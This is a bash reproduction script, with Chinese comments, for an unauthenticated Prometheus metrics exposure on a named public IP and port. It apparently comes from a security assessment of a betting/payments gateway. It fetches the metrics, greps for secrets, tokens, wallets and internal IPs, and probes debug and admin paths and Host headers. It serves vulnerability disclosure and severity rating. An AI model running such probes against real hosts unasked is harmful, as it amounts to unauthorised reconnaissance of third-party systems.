#!/usr/bin/env bash
# 34.76.101.51:5002 根路径未鉴权 Prometheus 指标 —— 复现脚本
# 用法: ./poc.sh [IP] [PORT]
# 说明: 裸 HTTP、无 TLS、Host 不参与路由；有系统代理必须 --noproxy '*'
set -u
IP="${1:-34.76.101.51}"
PORT="${2:-5002}"
B="http://${IP}:${PORT}"
OUT=m5002.txt

echo "=== [1] GET / （根路径，不是 /metrics）==="
curl -sk --noproxy '*' -D headers.txt "$B/" -o "$OUT"
head -8 headers.txt
echo "--- size ---"; wc -c "$OUT"; wc -l "$OUT"

echo "=== [2] Go 运行时 / 进程 / 采集计数 ==="
grep -E '^go_info|^go_goroutines|^go_threads|^process_start_time_seconds|^process_open_fds|^process_cpu_seconds_total|^promhttp_metric_handler_requests_total' "$OUT"
echo "--- 全量指标名 ---"
grep -E '^# HELP' "$OUT" | awk '{print $3}' | sort -u

echo "=== [3] 业务标签阴性快筛（0 命中才判 low）==="
if grep -aicE 'msisdn|phone|transaction|order|amount|wallet|token|secret|url|tenant|telebirr|betika|10\.[0-9]+\.|192\.168\.|172\.(1[6-9]|2[0-9]|3[01])\.' "$OUT" | grep -qv '^0$'; then
  echo "[!] 命中关键词，逐条人工确认后再升级定级"
else
  echo "[+] 仅 go_/process_/promhttp_ 指标，无业务字段"
fi

echo "=== [4] 边界：其它路径应全为 Go 默认 404 ==="
for p in metrics health healthz version debug/pprof/ debug/vars actuator graphql random-zq7x9k; do
  curl -sk --noproxy '*' -o /dev/null -w "/$p %{http_code} %{size_download}\n" "$B/$p"
done

echo "=== [5] Host 无关性对照 ==="
for h in telebirr.betika.co.tz gw.betika.co.tz stp betika.com zq7x9k.invalid; do
  curl -sk --noproxy '*' -H "Host: $h" -o /dev/null -w "Host:$h  %{http_code} %{size_download}\n" "$B/"
done

echo "=== [6] 无 TLS 确认 ==="
curl -sk --noproxy '*' -m 5 -o /dev/null -w "https %{http_code}\n" "https://${IP}:${PORT}/" || echo "[+] 无 TLS 服务"

# 判据: HTTP/1.1 200 + content-type: text/plain; version=0.0.4; charset=utf-8
#       + 无 Server 头 + chunked + 正文含 go_info{version="go1.26.3"} 1
# 定级: 指标名只有 go_*/process_*/promhttp_* 且业务关键词 0 命中 -> low